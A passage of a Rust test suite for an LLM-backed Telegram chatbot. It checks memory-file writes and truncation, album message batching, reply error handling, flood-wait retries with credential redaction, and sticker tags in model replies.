        text.chars().count() <= 1500 && text.contains("- #0"),
        "the write stays inside its cap"
    );
    std::fs::remove_file(&path)?;
    Ok(())
}

#[test]
fn concurrent_memory_file_writes_never_tear_the_file() -> Result<()> {
    let path = Arc::new(memfile("concurrent"));
    let mut handles = Vec::new();
    for snapshot in 0..8u32 {
        let path = path.clone();
        handles.push(std::thread::spawn(move || {
            for _ in 0..10 {
                let facts: Vec<Fact> = (0..40)
                    .map(|i| fact(i as i64, "成員", &format!("快照{snapshot}第{i}條記憶")))
                    .collect();
                memory::write_file(&path, &facts, memory::WRITE_CHARS).unwrap();
            }
        }));
    }
    for handle in handles {
        handle.join().unwrap();
    }
    let text = std::fs::read_to_string(&*path)?;
    // The survivor is exactly one complete snapshot: an interleaved write would
    // mix markers or leave a wrong line count behind.
    let winners: Vec<u32> = (0..8)
        .filter(|s| text.contains(&format!("快照{s}")))
        .collect();
    assert_eq!(
        winners.len(),
        1,
        "exactly one snapshot survives, never a blend"
    );
    assert_eq!(
        text.lines().filter(|l| l.starts_with("- #")).count(),
        40,
        "every line of the winning snapshot is present"
    );
    std::fs::remove_file(&*path)?;
    Ok(())
}

// --- code review fixes -------------------------------------------------------

#[test]
fn the_generated_memory_file_is_git_ignored() -> Result<()> {
    // MEMORY.md mirrors every active fact for all chats; an unignored copy would be
    // one `git add -A` away from being committed.
    let root = PathBuf::from(env!("CARGO_MANIFEST_DIR"));
    let gitignore = std::fs::read_to_string(root.join(".gitignore"))?;
    assert!(
        gitignore.lines().any(|l| l.trim() == "MEMORY.md"),
        "MEMORY.md must be ignored"
    );
    assert!(
        gitignore.lines().any(|l| l.trim() == "MEMORY.md.tmp.*"),
        "crash leftovers of the memory file must be ignored too"
    );
    Ok(())
}

#[test]
fn sources_carry_no_server_specific_paths() -> Result<()> {
    // Calibration helpers must not hardcode a deployment path: they silently read the
    // wrong file on any other machine.
    let mut queue = vec![PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("src")];
    while let Some(dir) = queue.pop() {
        for entry in std::fs::read_dir(&dir)? {
            let path = entry?.path();
            if path.is_dir() {
                queue.push(path);
            } else if path.extension().is_some_and(|e| e == "rs") {
                let text = std::fs::read_to_string(&path)?;
                assert!(
                    !text.contains(concat!("/", "root", "/")),
                    "{} must not hardcode a server path",
                    path.display()
                );
            }
        }
    }
    Ok(())
}

#[test]
fn memory_file_truncation_is_judged_in_characters_not_bytes() -> Result<()> {
    // ASCII-heavy files used to be cut by clip() without the omission marker: the old
    // check compared bytes against 4x the budget, which the two only agree on when the
    // average character is 4 bytes long.
    let ascii = memfile("ascii");
    std::fs::write(&ascii, "a".repeat(150))?;
    let block = memory::read_block(&ascii, 50);
    assert!(
        block.contains(&"a".repeat(50)),
        "the budget still reaches the prompt"
    );
    assert!(block.contains("已省略"), "cut ASCII content must be marked");
    std::fs::remove_file(&ascii)?;
    // A file that exactly fills the budget: nothing was dropped, so no false marker.
    let exact = memfile("exact");
    std::fs::write(&exact, "b".repeat(50))?;
    assert!(!memory::read_block(&exact, 50).contains("已省略"));
    std::fs::remove_file(&exact)?;
    // A file of 4-byte characters keeps going past the byte cap: also marked.
    let emoji = memfile("emoji");
    std::fs::write(&emoji, "😀".repeat(200))?;
    assert!(memory::read_block(&emoji, 50).contains("已省略"));
    std::fs::remove_file(&emoji)?;
    Ok(())
}

#[tokio::test]
async fn an_album_whose_named_row_is_not_first_stays_one_batch() -> Result<()> {
    // Telegram orders album items by update_id; the row that names the bot can come
    // after a caption-less photo. Splitting there would answer the mention without the
    // album's first photo, and treat that photo as unsolicited chatter.
    let db = Store::open(":memory:".into()).await?;
    db.ingest(
        vec![
            photo(1, -9, "supergroup", None, Some("a")),
            photo(2, -9, "supergroup", Some("@helper_bot 幫我看"), Some("a")),
            update(3, -9, 7, "下一則"),
        ],
        bot(),
        config(),
    )
    .await?;
    let batch = db.claim(-9, 16).await?;
    assert_eq!(
        batch.iter().map(|e| e.update.update_id).collect::<Vec<_>>(),
        vec![1, 2],
        "the named row continues the album"
    );
    assert_eq!(batch[0].kind, EventKind::Passive);
    assert_eq!(
        batch[1].kind,
        EventKind::Direct,
        "claim keeps each row's own kind so the batch can be routed by its strongest"
    );
    db.record_inputs(batch).await?;
    db.finish(vec![1, 2]).await?;
    let rest = db.claim(-9, 16).await?;
    assert_eq!(
        rest.iter().map(|e| e.update.update_id).collect::<Vec<_>>(),
        vec![3],
        "a later non-album message starts its own batch"
    );
    Ok(())
}

#[tokio::test]
async fn an_album_named_in_a_later_row_is_answered_as_one_direct_request() -> Result<()> {
    let (model, model_seen) = http_stub(model_turns(vec![sse_text("這隻貓很可愛")])).await;
    let (telegram, _) = telegram_stub().await;
    let mut cfg = config();
    cfg.llm_base = format!("{model}/v1");
    let store = Store::open(":memory:".into()).await?;
    let engine = engine(cfg.clone(), &store, telegram);
    store
        .ingest(
            vec![
                photo(1, -9, "supergroup", Some("這隻貓"), Some("a")),
                photo(2, -9, "supergroup", Some("@helper_bot 幫我看"), Some("a")),
                update(3, -9, 7, "下一則"),
            ],
            bot(),
            cfg,
        )
        .await?;
    engine.process_chat(-9).await?;
    let seen = model_seen.lock().unwrap().clone();
    assert_eq!(seen.len(), 1, "the album is answered exactly once");
    assert!(
        seen[0].contains("這隻貓") && seen[0].contains("幫我看"),
        "the reply sees every row of the album"
    );
    assert!(
        !seen[0].contains("【群聊插話】"),
        "a named album is a direct request, not chatter"
    );
    Ok(())
}

#[tokio::test]
async fn a_reply_that_tidies_to_nothing_gets_a_notice_not_a_panic() -> Result<()> {
    // A model that answers with only a copied speaker tag: tidy() empties the reply,
    // chunks() returns nothing, and parts[0] used to panic the whole worker turn.
    let (model, _) = http_stub(model_turns(vec![sse_text("【user:123】")])).await;
    let (telegram, telegram_seen) = telegram_stub().await;
    let mut cfg = config();
    cfg.llm_base = format!("{model}/v1");
    let store = Store::open(":memory:".into()).await?;
    let engine = engine(cfg.clone(), &store, telegram);
    store
        .ingest(vec![private(1, 5, "在嗎")], bot(), cfg)
        .await?;
    engine.process_chat(5).await?;

    let sent = telegram_seen.lock().unwrap().clone();
    assert!(
        sent.iter()
            .any(|r| r.contains("editMessageText") && r.contains("模型這次沒有產生內容")),
        "the placeholder is replaced with one honest notice"
    );
    assert!(
        !sent.iter().any(|r| r.contains("這次請求沒有完成")),
        "no duplicate apology for a case already explained"
    );
    let recent = store.recent(5, 10).await?;
    assert_eq!(recent.len(), 1, "nothing was said, so nothing is recorded");
    Ok(())
}

#[tokio::test]
async fn a_reply_that_cannot_be_booked_is_not_reported_as_failed() -> Result<()> {
    // record_reply runs after the reply is on screen; its input is recorded and the
    // prompt built before the model call, so dropping the messages table when the
    // model answers breaks exactly the bookkeeping step and nothing before it.
    let stamp = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .unwrap()
        .as_nanos();
    let db_path = std::env::temp_dir().join(format!("tgbot-booked-{stamp}.sqlite3"));
    let drop_path = db_path.clone();
    let (model, _) = http_stub(move |_, _| {
        if let Ok(db) = rusqlite::Connection::open(&drop_path) {
            let _ = db.execute_batch("DROP TABLE IF EXISTS messages;");
        }
        (200, "text/event-stream", sse_text("回答內容"))
    })
    .await;
    let (telegram, telegram_seen) = telegram_stub().await;
    let mut cfg = config();
    cfg.llm_base = format!("{model}/v1");
    let store = Store::open(db_path.clone()).await?;
    let engine = engine(cfg.clone(), &store, telegram);
    store
        .ingest(vec![private(1, 5, "問題")], bot(), cfg)
        .await?;
    engine.process_chat(5).await?;

    let sent = telegram_seen.lock().unwrap().clone();
    assert!(
        sent.iter().any(|r| r.contains("回答內容")),
        "the reply reached the chat"
    );
    assert!(
        !sent
            .iter()
            .any(|r| r.contains("這次請求沒有完成") || r.contains("這次回覆沒有完成")),
        "the user must not be told the request failed after it visibly succeeded"
    );
    for suffix in ["", "-wal", "-shm"] {
        let _ = std::fs::remove_file(format!("{}{suffix}", db_path.display()));
    }
    Ok(())
}

#[tokio::test]
async fn a_short_flood_wait_is_retried_once() -> Result<()> {
    use std::sync::atomic::{AtomicUsize, Ordering};
    let hits = Arc::new(AtomicUsize::new(0));
    let (base, seen) = {
        let hits = hits.clone();
        http_stub(move |path, _| {
            let first = hits.fetch_add(1, Ordering::SeqCst) == 0;
            if path.ends_with("/sendMessage") && first {
                (
                    429,
                    "application/json",
                    r#"{"ok":false,"error_code":429,"description":"Too Many Requests: retry after 1","parameters":{"retry_after":1}}"#
                        .to_string(),
                )
            } else {
                (
                    200,
                    "application/json",
                    r#"{"ok":true,"result":{"message_id":500}}"#.to_string(),
                )
            }
        })
        .await
    };
    let telegram = Telegram::with_base(&format!("{base}/botTEST")).unwrap();
    assert_eq!(telegram.send(5, "hi", None).await?, 500);
    assert_eq!(seen.lock().unwrap().len(), 2, "one wait, then the retry");
    Ok(())
}

#[tokio::test]
async fn a_long_flood_wait_fails_fast_and_hides_credentials() -> Result<()> {
    let (base, seen) = http_stub(|path, _| {
        if path.ends_with("/sendMessage") {
            (
                429,
                "application/json",
                r#"{"ok":false,"error_code":429,"description":"Too Many Requests: retry after 61 bot123456789:AAHdqLkdqL3xVGv","parameters":{"retry_after":61}}"#
                    .to_string(),
            )
        } else {
            (
                200,
                "application/json",
                r#"{"ok":true,"result":{"message_id":500}}"#.to_string(),
            )
        }
    })
    .await;
    let telegram = Telegram::with_base(&format!("{base}/botTEST")).unwrap();
    let started = std::time::Instant::now();
    let error = telegram.send(5, "hi", None).await.unwrap_err();
    assert!(
        started.elapsed() < std::time::Duration::from_secs(5),
        "a wait past the ceiling must fail fast, not sleep through it"
    );
    assert_eq!(seen.lock().unwrap().len(), 1, "no retry beyond the ceiling");
    let text = error.to_string();
    assert!(text.contains("retry after 61"), "description kept: {text}");
    assert!(
        text.contains("[redacted]"),
        "credential shape removed: {text}"
    );
    assert!(!text.contains("AAHdq"), "no token in the error: {text}");
    Ok(())
}

// --- auto sticker: the model's [sticker:label] tag in a reply ---------------

/// A Telegram double whose every method returns a message id, so a sticker send
/// succeeds the way it does in production.
async fn telegram_stub_ids() -> (Telegram, Arc<std::sync::Mutex<Vec<String>>>) {
    let (base, seen) = http_stub(|_, _| {
        (
            200,
            "application/json",
            r#"{"ok":true,"result":{"message_id":501}}"#.to_string(),
        )
    })
    .await;
    (
        Telegram::with_base(&format!("{base}/botTEST")).unwrap(),
        seen,
    )
}

#[tokio::test]
async fn a_configured_label_sends_one_sticker_and_never_shows_the_tag() -> Result<()> {
    let (model, _) =
        http_stub(model_turns(vec![sse_text("今天也很想你。\n[sticker:wave]")])).await;
    let (telegram, seen) = telegram_stub_ids().await;
    let mut cfg = config();
    cfg.llm_base = format!("{model}/v1");
    cfg.stickers_file = sticker_file("auto", "wave = CAACAgQAAxkBAAIwave\n")?;
    let store = Store::open(":memory:".into()).await?;
    let engine = engine(cfg.clone(), &store, telegram);
    store
        .ingest(vec![private(1, 5, "想我嗎")], bot(), cfg.clone())
        .await?;
    engine.process_chat(5).await?;

    let sent = seen.lock().unwrap().clone();
    let sticker_sends: Vec<&String> = sent
        .iter()
        .filter(|r| r.contains("/sendSticker"))
        .collect();
    assert_eq!(sticker_sends.len(), 1, "one configured label, one sticker");
    assert!(
        sticker_sends[0].contains("\"sticker\":\"CAACAgQAAxkBAAIwave\"")
            && sticker_sends[0].contains("\"chat_id\":5"),
        "the label resolves to its configured file_id: {}",
        sticker_sends[0]
    );
    // The tag itself never leaves the process: not in the streamed preview, the final
    // edit, the text chunks or the sticker request.
    for request in &sent {
        assert!(
            !request.contains("[sticker:"),
            "a raw tag reached Telegram: {request}"
        );
    }
    let recent = store.recent(5, 10).await?;
    let recorded = recent.last().map(|m| m.content.as_str()).unwrap_or("");
    assert!(
        recorded.contains("今天也很想你。"),
        "the text is part of the reply: {recorded:?}"
    );
    assert!(
        !recorded.contains("[sticker:"),
        "the recorded reply carries no tag: {recorded:?}"
    );
    std::fs::remove_file(&cfg.stickers_file)?;
    Ok(())
}

#[tokio::test]
async fn an_unknown_label_is_never_sent_and_the_text_still_lands() -> Result<()> {
    let (model, _) =
        http_stub(model_turns(vec![sse_text("好啊，走吧。\n[sticker:nope]")])).await;
    let (telegram, seen) = telegram_stub_ids().await;
    let mut cfg = config();
    cfg.llm_base = format!("{model}/v1");
    cfg.stickers_file = sticker_file("auto-unknown", "wave = CAACAgQAAxkBAAIwave\n")?;
    let store = Store::open(":memory:".into()).await?;
    let engine = engine(cfg.clone(), &store, telegram);
    store
        .ingest(vec![private(1, 5, "走吧")], bot(), cfg.clone())
        .await?;
    engine.process_chat(5).await?;

    let sent = seen.lock().unwrap().clone();
    assert!(
        !sent.iter().any(|r| r.contains("/sendSticker")),
        "a label outside the file is never sent: {sent:?}"
    );
    assert!(
        sent.iter().any(|r| r.contains("好啊，走吧。")),
        "the text still reaches the chat"
    );
    for request in &sent {
        assert!(
            !request.contains("[sticker:"),
            "a raw tag reached Telegram: {request}"
        );
    }
    std::fs::remove_file(&cfg.stickers_file)?;
    Ok(())
}

#[path = "cases/memory_engagement_stickers.rs"]
mod refinements;

#[path = "cases/jev_authority.rs"]
mod decisions;
